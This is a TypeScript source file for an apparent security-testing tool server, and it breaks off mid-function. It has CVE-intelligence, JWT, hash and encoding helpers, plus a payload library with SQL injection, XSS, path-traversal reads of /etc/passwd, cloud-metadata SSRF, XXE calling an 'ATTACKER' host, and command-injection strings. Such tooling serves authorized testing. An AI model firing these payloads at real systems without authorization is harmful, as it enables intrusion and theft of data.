import fs from "node:fs";
import path from "node:path";
import { z } from "zod";
import { defineTool } from "./types.js";
import { jsonResult, errorResult } from "../util/result.js";
import { runCommand, whichCli } from "../util/exec.js";
import { cacheGet, cacheSet, memoize } from "../util/cache.js";
import { politeFetch, noteResponse } from "../util/ratelimit.js";
import { checkScope } from "../util/scope.js";
import { resolveInsideWorkspace } from "../util/workspace.js";
import { tmpDir, rmSafe, parseJsonSafe, shQuote } from "../util/cli.js";

/* ------------------------------------------------------------------ */
/* cve_intel                                                           */
/* ------------------------------------------------------------------ */

const CVE_RE = /^CVE-\d{4}-\d{4,}$/i;
const NUCLEI_DIRS = ["/opt/nuclei-templates", "/home/hunter/nuclei-templates", path.join(process.env.HOME ?? "", "nuclei-templates")].filter((d) => d && fs.existsSync(d));

function findNucleiTemplates(cve: string): string[] {
  const id = cve.toLowerCase();
  const found: string[] = [];
  const deadline = Date.now() + 3000;
  let visited = 0;
  const walk = (dir: string, rel: string) => {
    if (Date.now() > deadline || found.length >= 30 || visited > 12_000) return;
    let entries: fs.Dirent[];
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      return;
    }
    for (const e of entries) {
      if (Date.now() > deadline || found.length >= 30 || visited > 12_000) return;
      const p = path.join(dir, e.name);
      const r = rel ? `${rel}/${e.name}` : e.name;
      if (e.isDirectory()) walk(p, r);
      else if (e.isFile() && /\.ya?ml$/i.test(e.name)) {
        visited += 1;
        if (e.name.toLowerCase().includes(id)) found.push(r.replace(/\.ya?ml$/i, ""));
        else {
          try {
            const st = fs.statSync(p);
            if (st.size < 300_000) {
              const content = fs.readFileSync(p, "utf8");
              if (content.toLowerCase().includes(id)) found.push(r.replace(/\.ya?ml$/i, ""));
            }
          } catch {
            /* ignore */
          }
        }
      }
    }
  };
  for (const d of NUCLEI_DIRS) walk(d, "");
  return [...new Set(found)];
}

async function fetchJson(url: string, opts: { headers?: Record<string, string>; timeoutMs?: number; maxWaitMs?: number } = {}): Promise<{ status: number; data: any }> {
  const res = await politeFetch(
    url,
    { headers: { "user-agent": "hunter-mcp", accept: "application/json", ...(opts.headers ?? {}) }, signal: AbortSignal.timeout(opts.timeoutMs ?? 20_000) },
    { maxWaitMs: opts.maxWaitMs },
  );
  noteResponse(url, res.status, res.headers.get("retry-after"));
  const text = await res.text();
  let data: any = undefined;
  try {
    data = JSON.parse(text);
  } catch {
    data = { raw: text.slice(0, 1000) };
  }
  return { status: res.status, data };
}

async function kevLookup(cve: string): Promise<{ entry?: any; error?: string }> {
  let feed = cacheGet<any>("kev:feed");
  if (!feed) {
    try {
      const r = await fetchJson("https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json", { timeoutMs: 25_000 });
      if (r.status !== 200 || !Array.isArray(r.data?.vulnerabilities)) return { error: `KEV feed retornou HTTP ${r.status}` };
      feed = r.data;
      cacheSet("kev:feed", feed, 6 * 3600_000);
    } catch (err) {
      return { error: `KEV feed falhou: ${err instanceof Error ? err.message : String(err)}` };
    }
  }
  const v = (feed.vulnerabilities as any[]).find((x) => String(x.cveID).toUpperCase() === cve.toUpperCase());
  return v
    ? { entry: { cveID: v.cveID, vendorProject: v.vendorProject, product: v.product, name: v.vulnerabilityName, dateAdded: v.dateAdded, dueDate: v.requiredAction, requiredAction: v.requiredAction, knownRansomwareCampaignUse: v.knownRansomwareCampaignUse, notes: v.notes, knownExploited: true } }
    : { entry: { cveID: cve, knownExploited: false } };
}

function parseNvd(data: any, cveId: string) {
  const v = data?.vulnerabilities?.[0]?.cve;
  if (!v) return null;
  const descs: any[] = v.descriptions ?? [];
  const description = descs.find((d) => d.lang === "en")?.value ?? descs[0]?.value ?? "";
  const metrics = v.metrics ?? {};
  const m = metrics.cvssMetricV31?.[0] ?? metrics.cvssMetricV30?.[0] ?? metrics.cvssMetricV2?.[0];
  const cvss = m?.cvssData ? { version: m.cvssData.version, score: m.cvssData.baseScore, severity: m.cvssData.baseSeverity ?? m.baseSeverity, vector: m.cvssData.vectorString } : null;
  const weaknesses = (v.weaknesses ?? []).flatMap((w: any) => (w.description ?? []).map((d: any) => d.value)).filter(Boolean);
  return {
    id: v.id ?? cveId,
    description,
    published: v.published,
    lastModified: v.lastModified,
    status: v.vulnStatus,
    cvss,
    cwe: [...new Set(weaknesses)],
    references: (v.references ?? []).slice(0, 15).map((r: any) => r.url),
  };
}

export const cveIntel = defineTool({
  name: "cve_intel",
  description:
    "Inteligência agregada de uma CVE (cache 24h no mesmo dia): NVD (descrição/CVSS/CWE/referências) + EPSS (probabilidade de exploração) + CISA KEV (explorada ativamente) + templates do nuclei locais que citam a CVE + exploits no searchsploit (se instalado) + repositórios PoC no GitHub. Retorna {cve_id, found, nvd, epss, kev, nuclei_templates, searchsploit, pocs, errors}.",
  shape: {
    cve_id: z.string().regex(CVE_RE, "CVE inválida (use CVE-AAAA-NNNN)").describe("Identificador CVE, ex.: CVE-2021-44228"),
    include_pocs: z.boolean().optional().describe("Buscar PoCs no GitHub (default true; use GITHUB_TOKEN para mais limite)"),
    timeout_ms: z.number().int().positive().max(60_000).optional().describe("Timeout de cada fonte em ms (default 20000)"),
  },
  run: async (args) => {
    const cve = args.cve_id.toUpperCase();
    const includePocs = args.include_pocs !== false;
    return await memoize(["cve_intel", cve, includePocs], 24 * 3600_000, async () => {
      const timeoutMs = args.timeout_ms ?? 20_000;
      const errors: string[] = [];
      const nvdKey = process.env.NVD_API_KEY;
      const [nvdR, epssR, kevR] = await Promise.allSettled([
        fetchJson(`https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=${encodeURIComponent(cve)}`, { headers: nvdKey ? { apiKey: nvdKey } : {}, timeoutMs }),
        fetchJson(`https://api.first.org/data/v1/epss?cve=${encodeURIComponent(cve)}`, { timeoutMs }),
        kevLookup(cve),
      ]);
      let nvd: any = null;
      if (nvdR.status === "fulfilled") {
        if (nvdR.value.status === 200) nvd = parseNvd(nvdR.value.data, cve);
        else errors.push(`NVD HTTP ${nvdR.value.status}`);
      } else errors.push(`NVD: ${nvdR.reason instanceof Error ? nvdR.reason.message : String(nvdR.reason)}`);

      let epss: any = null;
      if (epssR.status === "fulfilled") {
        const row = Array.isArray(epssR.value.data?.data) ? epssR.value.data.data[0] : undefined;
        if (row) epss = { score: Number(row.epss), percentile: Number(row.percentile), date: row.date };
        else if (epssR.value.status !== 200) errors.push(`EPSS HTTP ${epssR.value.status}`);
      } else errors.push(`EPSS: ${epssR.reason instanceof Error ? epssR.reason.message : String(epssR.reason)}`);

      let kev: any = null;
      if (kevR.status === "fulfilled") {
        if (kevR.value.error) errors.push(kevR.value.error);
        else kev = kevR.value.entry;
      } else errors.push(`KEV: ${kevR.reason instanceof Error ? kevR.reason.message : String(kevR.reason)}`);

      // searchsploit (local ExploitDB), se existir
      let searchsploit: { installed: boolean; exploits: any[] } = { installed: false, exploits: [] };
      const ssBin = whichCli("searchsploit");
      if (ssBin) {
        searchsploit.installed = true;
        try {
          const out = await runCommand(`${shQuote(ssBin)} --json ${shQuote(cve)}`, { timeoutMs: 20_000, maxBytes: 1024 * 1024 });
          const parsed = parseJsonSafe(out.stdout) as any;
          const rows = Array.isArray(parsed?.RESULTS?.exploitdb) ? parsed.RESULTS.exploitdb : Array.isArray(parsed?.RESULTS) ? parsed.RESULTS : [];
          searchsploit.exploits = rows.slice(0, 20).map((r: any) => ({ id: r["EDB-ID"] ?? r.id, title: typeof r.Title === "string" ? r.Title : r.Title?.en ?? r.title, type: r.Type, platform: r.Platform, date: r.Date, path: r.Path }));
        } catch (err) {
          errors.push(`searchsploit: ${err instanceof Error ? err.message : String(err)}`);
        }
      }

      const nucleiTemplates = findNucleiTemplates(cve);

      let pocs: any[] = [];
      if (includePocs) {
        try {
          const headers: Record<string, string> = { accept: "application/vnd.github+json", "x-github-api-version": "2022-11-28" };
          if (process.env.GITHUB_TOKEN) headers.authorization = `Bearer ${process.env.GITHUB_TOKEN}`;
          const gh = await fetchJson(`https://api.github.com/search/repositories?q=${encodeURIComponent(cve)}&sort=stars&order=desc&per_page=10`, { headers, timeoutMs });
          if (gh.status === 200 && Array.isArray(gh.data?.items)) {
            pocs = gh.data.items.slice(0, 10).map((r: any) => ({ full_name: r.full_name, url: r.html_url, stars: r.stargazers_count, description: r.description ? String(r.description).slice(0, 200) : undefined, updated_at: r.updated_at }));
          } else errors.push(`GitHub search HTTP ${gh.status}${gh.status === 403 ? " (rate limit; defina GITHUB_TOKEN)" : ""}`);
        } catch (err) {
          errors.push(`GitHub search: ${err instanceof Error ? err.message : String(err)}`);
        }
      }

      return jsonResult({
        cve_id: cve,
        found: Boolean(nvd || kev?.knownExploited || searchsploit.exploits.length || nucleiTemplates.length),
        nvd,
        epss,
        kev,
        nuclei_templates: nucleiTemplates,
        searchsploit,
        pocs,
        errors,
      });
    });
  },
});

/* ------------------------------------------------------------------ */
/* jwt_analyze                                                         */
/* ------------------------------------------------------------------ */

function b64urlDecode(s: string): string {
  const pad = s.length % 4 === 0 ? "" : "=".repeat(4 - (s.length % 4));
  return Buffer.from(s.replace(/-/g, "+").replace(/_/g, "/") + pad, "base64").toString("utf8");
}

export const jwtAnalyze = defineTool({
  name: "jwt_analyze",
  description:
    "Decodifica e analisa um JWT (sem verificar assinatura): {validFormat, header, payload, signatureLength, times:{iat,exp,nbf em ISO}, expired, flags:[...], notes}. Aponta alg none, ausência de exp, jku/x5u, kid suspeito e claims sensíveis. Aceita prefixo 'Bearer '.",
  shape: {
    token: z.string().min(10).max(16_000).describe("JWT (header.payload.signature) ou 'Bearer <jwt>'"),
  },
  run: async (args) => {
    const raw = args.token.trim().replace(/^Bearer\s+/i, "");
    const parts = raw.split(".");
    if (parts.length < 2) return errorResult("JWT inválido: esperado header.payload[.signature]");
    let header: any;
    let payload: any;
    try {
      header = JSON.parse(b64urlDecode(parts[0]));
    } catch (err) {
      return errorResult(`header do JWT não é JSON/base64url válido: ${err instanceof Error ? err.message : String(err)}`);
    }
    try {
      payload = JSON.parse(b64urlDecode(parts[1]));
    } catch (err) {
      return errorResult(`payload do JWT não é JSON/base64url válido: ${err instanceof Error ? err.message : String(err)}`);
    }
    const flags: string[] = [];
    const notes: string[] = [];
    const alg = String(header?.alg ?? "ausente");
    const signature = parts[2] ?? "";
    if (parts.length !== 3) flags.push("jwt_sem_assinatura");
    if (/^none$/i.test(alg)) flags.push("alg_none");
    if (parts.length === 3 && signature === "") flags.push("assinatura_vazia");
    if (/^HS/i.test(alg)) notes.push(`alg ${alg} simétrico: testar se a chave é fraca/guessable (ex.: jwt-hashcat) em ambiente autorizado.`);
    if (/^(RS|ES|PS)/i.test(alg)) notes.push(`alg ${alg} assimétrico: verificar confusão de algoritmo (RS256→HS256) se a chave pública estiver exposta.`);
    if (header?.jku) flags.push("header_jku");
    if (header?.x5u) flags.push("header_x5u");
    if (header?.kid !== undefined) notes.push(`kid presente: ${String(header.kid).slice(0, 120)} (testar path traversal/injeção SQL se aplicável).`);
    if (payload?.exp === undefined) flags.push("sem_exp");
    const nowSec = Math.floor(Date.now() / 1000);
    const times: Record<string, string> = {};
    let expired: boolean | undefined;
    for (const k of ["iat", "nbf", "exp"]) {
      const v = payload?.[k];
      if (typeof v === "number") {
        times[k] = new Date(v * 1000).toISOString();
        if (k === "exp") expired = v < nowSec;
      }
    }
    if (expired === true) flags.push("expirado");
    const sensitive = ["password", "passwd", "secret", "token", "api_key", "apikey", "credit_card", "ssn", "cpf", "role", "admin", "is_admin"];
    for (const k of Object.keys(payload ?? {})) {
      if (sensitive.includes(k.toLowerCase())) flags.push(`claim_sensivel:${k}`);
    }
    if (/eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+/.test(JSON.stringify(payload))) notes.push("payload contém outro JWT aninhado.");
    return jsonResult({
      validFormat: parts.length === 3,
      header,
      payload,
      signatureLength: signature.length,
      alg,
      times,
      ...(expired !== undefined ? { expired } : {}),
      flags,
      notes,
    });
  },
});

/* ------------------------------------------------------------------ */
/* encode_decode                                                       */
/* ------------------------------------------------------------------ */

const DECODE_OPS = ["url_encode", "url_decode", "base64_encode", "base64_decode", "base64url_encode", "base64url_decode", "hex_encode", "hex_decode", "html_encode", "html_decode", "rot13", "json_escape", "json_unescape", "unicode_escape", "unicode_unescape"] as const;

function htmlEncode(s: string): string {
  return s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}
function htmlDecode(s: string): string {
  return s
    .replace(/&lt;/gi, "<")
    .replace(/&gt;/gi, ">")
    .replace(/&quot;/gi, '"')
    .replace(/&#0?39;|&apos;/gi, "'")
    .replace(/&amp;/gi, "&")
    .replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCodePoint(parseInt(h, 16)))
    .replace(/&#(\d+);/g, (_, d) => String.fromCodePoint(Number(d)));
}

export const encodeDecode = defineTool({
  name: "encode_decode",
  description:
    "Codifica/decodifica texto para PoCs e payloads: url_encode, url_decode, base64_encode, base64_decode, base64url_encode, base64url_decode, hex_encode, hex_decode, html_encode, html_decode, rot13, json_escape, json_unescape, unicode_escape, unicode_unescape. Retorna {op, inputLength, output}.",
  shape: {
    op: z.enum(DECODE_OPS).describe("Operação"),
    text: z.string().max(500_000).describe("Texto de entrada"),
  },
  run: async (args) => {
    const { op, text } = args;
    try {
      let output: string;
      switch (op) {
        case "url_encode":
          output = encodeURIComponent(text);
          break;
        case "url_decode":
          output = decodeURIComponent(text.replace(/\+/g, " "));
          break;
        case "base64_encode":
          output = Buffer.from(text, "utf8").toString("base64");
          break;
        case "base64_decode": {
          const clean = text.replace(/\s+/g, "");
          if (!/^[A-Za-z0-9+/]*={0,2}$/.test(clean) || clean.length % 4 === 1) return errorResult("base64 inválido");
          output = Buffer.from(clean, "base64").toString("utf8");
          break;
        }
        case "base64url_encode":
          output = Buffer.from(text, "utf8").toString("base64url");
          break;
        case "base64url_decode":
          output = Buffer.from(text.replace(/\s+/g, ""), "base64url").toString("utf8");
          break;
        case "hex_encode":
          output = Buffer.from(text, "utf8").toString("hex");
          break;
        case "hex_decode": {
          const clean = text.replace(/\s+/g, "").replace(/^0x/i, "");
          if (clean.length % 2 !== 0 || !/^[0-9a-fA-F]*$/.test(clean)) return errorResult("hex inválido (use pares de dígitos hex)");
          output = Buffer.from(clean, "hex").toString("utf8");
          break;
        }
        case "html_encode":
          output = htmlEncode(text);
          break;
        case "html_decode":
          output = htmlDecode(text);
          break;
        case "rot13":
          output = text.replace(/[a-zA-Z]/g, (c) => String.fromCharCode((c <= "Z" ? 90 : 122) >= c.charCodeAt(0) + 13 ? c.charCodeAt(0) + 13 : c.charCodeAt(0) - 13));
          break;
        case "json_escape":
          output = JSON.stringify(text).slice(1, -1);
          break;
        case "json_unescape":
          output = JSON.parse(`"${text.replace(/"/g, '\\"')}"`);
          break;
        case "unicode_escape":
          output = [...text].map((ch) => (ch.charCodeAt(0) > 127 ? `\\u${ch.charCodeAt(0).toString(16).padStart(4, "0")}` : ch)).join("");
          break;
        case "unicode_unescape":
          output = text.replace(/\\u\{([0-9a-fA-F]+)\}|\\u([0-9a-fA-F]{4})/g, (_, a, b) => String.fromCodePoint(parseInt(a ?? b, 16)));
          break;
      }
      return jsonResult({ op, inputLength: text.length, output });
    } catch (err) {
      return errorResult(`${op} falhou: ${err instanceof Error ? err.message : String(err)}`);
    }
  },
});

/* ------------------------------------------------------------------ */
/* hash_identify                                                       */
/* ------------------------------------------------------------------ */

const HEX_RE = /^[0-9a-fA-F]+$/;

export const hashIdentify = defineTool({
  name: "hash_identify",
  description:
    "Identifica o tipo provável de um hash por prefixo/tamanho/formato, com modos do hashcat e john: {hash, length, charset, candidates:[{name,hashcatMode,johnFormat,confidence,notes}]}. Ex.: bcrypt ($2y$), argon2, md5crypt/sha256crypt/sha512crypt, NTLM, MD5/SHA1/SHA2, MySQL/MSSQL, JWT? (use jwt_analyze).",
  shape: {
    hash: z.string().min(4).max(2000).describe("Hash a identificar (uma linha)"),
  },
  run: async (args) => {
    const h = args.hash.trim();
    const len = h.length;
    const candidates: Array<{ name: string; hashcatMode?: number; johnFormat?: string; confidence: "high" | "medium" | "low"; notes?: string }> = [];
    const add = (name: string, confidence: "high" | "medium" | "low", hashcatMode?: number, johnFormat?: string, notes?: string) => candidates.push({ name, confidence, hashcatMode, johnFormat, notes });
    if (/^\$2[abxy]?\$\d{2}\$[./A-Za-z0-9]{53}$/.test(h)) add("bcrypt", "high", 3200, "bcrypt");
    else if (/^\$argon2(?:id|i|d)\$/.test(h)) add("Argon2", "high", 6100, "argon2");
    else if (/^\$y\$/.test(h)) add("yescrypt", "high", undefined, "yescrypt");
    else if (/^\$6\$/.test(h)) add("sha512crypt (Linux)", "high", 1800, "sha512crypt");
    else if (/^\$5\$/.test(h)) add("sha256crypt (Linux)", "high", 7400, "sha256crypt");
    else if (/^\$1\$/.test(h)) add("md5crypt (Linux)", "high", 500, "md5crypt");
    else if (/^\$krb5pa\$/.test(h)) add("Kerberos PA", "high", 19900, "krb5pa-md5");
    else if (/^\$krb5tgs\$/.test(h)) add("Kerberos TGS (Kerberoast)", "high", 13100, "krb5tgs");
    else if (/^\{SSHA\}/i.test(h)) add("SSHA (LDAP)", "high", 111, "ssha");
    else if (/^\{SHA\}/i.test(h)) add("SHA1 base64 (LDAP)", "high", 101, "raw-sha1");
    else if (/^0x0100[0-9A-Fa-f]{88,}$/.test(h)) add("MSSQL 2012+ (SHA1/SHA512)", "high", 1731, "mssql12");
    else if (/^\*[0-9A-Fa-f]{40}$/.test(h)) add("MySQL 4.1+ (mysql_native_password)", "high", 300, "mysql-sha1");
    else if (/^[0-9a-fA-F]+$/.test(h)) {
      if (len === 16) add("CRC-64 / hash curto (16 hex)", "low", undefined, undefined, "também pode ser MySQL323 (8 bytes)")
      ;if (len === 32) {
        add("MD5", "high", 0, "raw-md5");
        add("NTLM", "medium", 1000, "nt");
        add("MD4", "low", 900, "raw-md4");
        add("LM", "low", 3000, "lm", "hash LM em maiúsculas (14 chars)");
      } else if (len === 40) {
        add("SHA1", "high", 100, "raw-sha1");
        add("MySQL 4.1+ (sem *)", "low", 300, "mysql-sha1");
      } else if (len === 56) add("SHA-224", "medium", 1300, "raw-sha224");
      else if (len === 64) {
        add("SHA-256", "high", 1400, "raw-sha256");
        add("SHA3-256", "low", 17400, "raw-sha3-256");
        add("BLAKE2s-256", "low", 600, "blake2s-256");
      } else if (len === 96) add("SHA-384", "high", 10800, "raw-sha384");
      else if (len === 128) {
        add("SHA-512", "high", 1700, "raw-sha512");
        add("SHA3-512", "low", 17600, "raw-sha3-512");
        add("Whirlpool", "low", 6100, "whirlpool");
      } else if (len === 8) add("CRC-32", "low");
      else if (len === 13) add("DES(Unix) crypt", "medium", 1500, "descrypt");
      else add("hex desconhecido", "low", undefined, undefined, "tamanho não corresponde aos hashes comuns");
    } else if (/^[A-Za-z0-9+/]+={0,2}$/.test(h) && len === 28) add("hash base64 28 chars (ex.: SHA-1/MySQL?)", "low");
    else add("formato desconhecido", "low", undefined, undefined, "não parece hash hex/base64 comum");
    const charset = /^[0-9a-fA-F]+$/.test(h) ? "hex" : /^[A-Za-z0-9+/=]+$/.test(h) ? "base64" : "outros";
    return jsonResult({ hash: len > 120 ? `${h.slice(0, 60)}…` : h, length: len, charset, candidates });
  },
});

/* ------------------------------------------------------------------ */
/* payloads                                                            */
/* ------------------------------------------------------------------ */

type Payload = { label: string; value: string; notes?: string };
const PAYLOADS: Record<string, Payload[]> = {
  sqli: [
    { label: "aspas simples", value: "'", notes: "detecta erro de sintaxe/500" },
    { label: "boolean OR true", value: "' OR '1'='1", notes: "comparar tamanho/resposta com ' OR '1'='2" },
    { label: "boolean OR 1=1 comentário", value: "' OR 1=1-- -" },
    { label: "boolean AND false", value: "' AND 1=2-- -", notes: "controle negativo" },
    { label: "aspas duplas OR", value: '" OR "1"="1' },
    { label: "parenteses OR", value: "') OR ('1'='1" },
    { label: "comentário inline", value: "'/**/OR/**/1=1-- -" },
    { label: "admin bypass", value: "admin'-- -" },
    { label: "UNION NULLs", value: "' UNION SELECT NULL-- -", notes: "ajustar número de colunas" },
    { label: "UNION 2 colunas", value: "' UNION SELECT 'a','b'-- -" },
    { label: "stacked query", value: "1; SELECT 1-- -" },
    { label: "order by probe", value: "' ORDER BY 1-- -", notes: "incrementar até erro para achar nº de colunas" },
  ],
  xss: [
    { label: "script tag", value: "<script>alert(1)</script>" },
    { label: "img onerror", value: '<img src=x onerror="alert(1)">' },
    { label: "svg onload", value: '"><svg/onload="alert(1)">' },
    { label: "details ontoggle", value: "'><details open ontoggle=\"alert(1)\">" },
    { label: "javascript uri", value: "javascript:alert(1)" },
    { label: "iframe srcdoc", value: '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>' },
    { label: "dash array", value: '-alert(1)-' },
    { label: "aviso em HTML", value: "<b>hunter-xss</b>", notes: "marcador inofensivo para refletido" },
  ],
  lfi: [
    { label: "unix passwd", value: "../../../../etc/passwd" },
    { label: "unix encoded", value: "..%2f..%2f..%2f..%2fetc%2fpasswd" },
    { label: "double encode", value: "..%252f..%252f..%252fetc%252fpasswd" },
    { label: "nested traversal", value: "....//....//....//etc/passwd" },
    { label: "proc environ", value: "/proc/self/environ" },
    { label: "php filter base64", value: "php://filter/convert.base64-encode/resource=index.php" },
    { label: "file uri", value: "file:///etc/passwd" },
    { label: "windows win.ini", value: "..\\..\\..\\windows\\win.ini" },
    { label: "null byte (legado)", value: "/etc/passwd%00" },
  ],
  ssrf: [
    { label: "loopback", value: "http://127.0.0.1:80/" },
    { label: "localhost", value: "http://localhost:80/" },
    { label: "metadata AWS/Azure/GCP", value: "http://169.254.169.254/latest/meta-data/" },
    { label: "metadata GCP alt", value: "http://metadata.google.internal/computeMetadata/v1/", notes: "precisa do header Metadata-Flavor: Google" },
    { label: "ipv6 loopback", value: "http://[::1]:80/" },
    { label: "decimal loopback", value: "http://2130706433:80/" },
    { label: "hex loopback", value: "http://0x7f000001:80/" },
    { label: "userinfo bypass", value: "http://127.0.0.1:80@allowed.example/" },
    { label: "file scheme", value: "file:///etc/passwd", notes: "só quando o wrapper aceitar file://" },
    { label: "gopher redis probe", value: "gopher://127.0.0.1:6379/_INFO", notes: "apenas alvos autorizados" },
  ],
  ssti: [
    { label: "jinja/twig math", value: "{{7*7}}", notes: "esperar 49" },
    { label: "jinja str", value: "{{7*'7'}}", notes: "jinja → 7777777; twig → 49" },
    { label: "freemarker/velocity", value: "${7*7}" },
    { label: "erb", value: "<%= 7*7 %>" },
    { label: "ruby", value: "#{7*7}" },
    { label: "mako", value: "${7*7}" },
    { label: "groovy", value: "${7*7}" },
    { label: "django config probe", value: "{{settings.SECRET_KEY}}", notes: "só em ambiente autorizado" },
  ],
  xxe: [
    { label: "file entity", value: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>' },
    { label: "parameter entity http", value: '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER/xxe.dtd">%xxe;]><foo/>', notes: "troque ATTACKER pelo seu listener" },
    { label: "php expect (se enabled)", value: '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php">]><foo>&xxe;</foo>' },
    { label: "svg xxe", value: '<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>' },
  ],
  open_redirect: [
    { label: "scheme relative", value: "//evil.example/" },
    { label: "https", value: "https://evil.example/" },
    { label: "backslash", value: "/\\evil.example/" },
    { label: "encoded slashes", value: "%2f%2fevil.example/" },
    { label: "userinfo trick", value: "https://allowed.example@evil.example/" },
    { label: "path bypass", value: "//evil.example/%2f.." },
    { label: "crlf encoded", value: "%0d%0aLocation:%20https://evil.example/" },
  ],
  command_injection: [
    { label: "semicolon", value: ";id" },
    { label: "pipe", value: "|id" },
    { label: "ampersand", value: "& id" },
    { label: "and", value: "&& id" },
    { label: "or", value: "|| id" },
    { label: "backticks", value: "`id`" },
    { label: "dollar paren", value: "$(id)" },
    { label: "newline", value: "%0aid" },
    { label: "windows", value: "&whoami" },
  ],
  nosql: [
    { label: "ne vazio", value: '{"$ne": ""}' },
    { label: "gt vazio", value: '{"$gt": ""}' },
    { label: "regex", value: '{"$regex": ".*"}' },
    { label: "username/password ne", value: '{"username":{"$ne":null},"password":{"$ne":null}}' },
    { label: "js always true", value: "' || '1'=='1" },
    { label: "where true", value: '{"$where": "return true"}' },
  ],
  crlf: [
    { label: "header inject encoded", value: "%0d%0aX-Hunter-Injected: 1" },
    { label: "raw", value: "\r\nX-Hunter-Injected: 1" },
    { label: "lf only", value: "%0aX-Hunter-Injected: 1" },
    { label: "set-cookie", value: "%0d%0aSet-Cookie: hunter=1" },
  ],
  prototype_pollution: [
    { label: "bracket proto", value: "__proto__[polluted]=1" },
    { label: "constructor proto", value: "constructor[prototype][polluted]=1" },
    { label: "json proto", value: '{"__proto__":{"polluted":true}}' },
    { label: "json constructor", value: '{"constructor":{"prototype":{"polluted":true}}}' },
  ],
};

export const payloads = defineTool({
  name: "payloads",
  description:
    "Biblioteca curada de payloads de teste (sem geração por LLM) por categoria: sqli, xss, lfi, ssrf, ssti, xxe, open_redirect, command_injection, nosql, crlf, prototype_pollution. Retorna {category, count, payloads:[{label,value,notes?}]}. Use como ponto de partida e adapte ao contexto (encoding, parâmetro, método).",
  shape: {
    category: z.enum(["sqli", "xss", "lfi", "ssrf", "ssti", "xxe", "open_redirect", "command_injection", "nosql", "crlf", "prototype_pollution"]).optional().describe("Categoria de payloads; omita para listar categorias"),
    context: z.string().max(200).optional().describe("Anotação livre (ex.: 'parâmetro q em JSON') — devolvida na resposta"),
  },
  run: async (args) => {
    if (!args.category) return jsonResult({ categories: Object.entries(PAYLOADS).map(([k, v]) => ({ category: k, count: v.length })) });
    const list = PAYLOADS[args.category];
    return jsonResult({ category: args.category, ...(args.context ? { context: args.context } : {}), count: list.length, payloads: list });
  },
});

/* ------------------------------------------------------------------ */
/* openapi_parse                                                       */
/* ------------------------------------------------------------------ */

type YamlLine = { indent: number; content: string };

function parseScalar(raw: string): unknown {
  const s = raw.trim();
  if (s === "" || s === "~" || /^null$/i.test(s)) return null;
  if (/^(true|false)$/i.test(s)) return /^true$/i.test(s);
  if (/^-?\d+(\.\d+)?$/.test(s)) return Number(s);
  if ((s.startsWith('"') && s.endsWith('"')) || (s.startsWith("'") && s.endsWith("'"))) {
    const q = s[0];
    const inner = s.slice(1, -1);
    return q === '"' ? inner.replace(/\\"/g, '"').replace(/\\n/g, "\n").replace(/\\t/g, "\t").replace(/\\\\/g, "\\") : inner.replace(/''/g, "'");
  }
  if (s.startsWith("{") || s.startsWith("[")) {
    try {
      return JSON.parse(s);
    } catch {
      // flow YAML simples: {a: b, c: [d, e]}
      const flow = (t: string): unknown => {
        const x = t.trim();
        if (x.startsWith("[") && x.endsWith("]")) return splitFlow(x.slice(1, -1)).map(flow);
        if (x.startsWith("{") && x.endsWith("}")) {
          const out: Record<string, unknown> = {};
          for (const part of splitFlow(x.slice(1, -1))) {
            const idx = part.indexOf(":");
            if (idx >= 0) out[String(parseScalar(part.slice(0, idx)))] = flow(part.slice(idx + 1));
          }
          return out;
        }
        return parseScalar(x);
      };
      return flow(s);
    }
  }
  return s;
}

function splitFlow(s: string): string[] {
  const parts: string[] = [];
  let depth = 0;
  let quote = "";
  let cur = "";
  for (const ch of s) {
    if (quote) {
      cur += ch;
      if (ch === quote) quote = "";
      continue;
    }
    if (ch === '"' || ch === "'") {
      quote = ch;
      cur += ch;
    } else if (ch === "{" || ch === "[") {
      depth += 1;
      cur += ch;
    } else if (ch === "}" || ch === "]") {
      depth -= 1;
      cur += ch;
    } else if (ch === "," && depth === 0) {
      parts.push(cur.trim());
      cur = "";
    } else cur += ch;
  }
  if (cur.trim()) parts.push(cur.trim());
  return parts;
}

/** YAML mínimo (mapas/listas/escalares/flow) para OpenAPI quando não há JSON/PyYAML. */
function parseYamlLite(text: string): unknown {
  const rawLines = text.replace(/\r\n/g, "\n").split("\n");
  const lines: YamlLine[] = [];
  for (const raw of rawLines) {
    if (!raw.trim() || raw.trim().startsWith("#") || raw.trim() === "---") continue;
    if (raw.includes("\t")) throw new Error("YAML com TAB não suportado");
    const indent = raw.length - raw.trimStart().length;
    let content = raw.trim();
    // remove comentário inline fora de aspas (best effort)
    let q = "";
    for (let i = 0; i < content.length; i++) {
      const c = content[i];
      if (q) {
        if (c === q) q = "";
      } else if (c === '"' || c === "'") q = c;
      else if (c === "#" && (i === 0 || content[i - 1] === " ")) {
        content = content.slice(0, i).trimEnd();
        break;
      }
    }
    if (content) lines.push({ indent, content });
  }
  let pos = 0;
  const splitKey = (s: string): { key: string; rest: string } | null => {
    let q = "";
    let depth = 0;
    for (let i = 0; i < s.length; i++) {
      const c = s[i];
      if (q) {
        if (c === q) q = "";
      } else if (c === '"' || c === "'") q = c;
      else if (c === "{" || c === "[") depth += 1;
      else if (c === "}" || c === "]") depth -= 1;
      else if (c === ":" && depth === 0 && (i === s.length - 1 || s[i + 1] === " ")) return { key: String(parseScalar(s.slice(0, i).trim())), rest: s.slice(i + 1).trim() };
    }
    return null;
  };
  const parseBlock = (indent: number): unknown => {
    const first = lines[pos];
    if (!first) return null;
    if (first.content.startsWith("- ") || first.content === "-") return parseList(first.indent);
    return parseMap(first.indent);
  };
  const parseList = (indent: number): unknown[] => {
    const arr: unknown[] = [];
    while (pos < lines.length && lines[pos].indent === indent && (lines[pos].content.startsWith("- ") || lines[pos].content === "-")) {
      const rest = lines[pos].content === "-" ? "" : lines[pos].content.slice(2).trim();
      pos += 1;
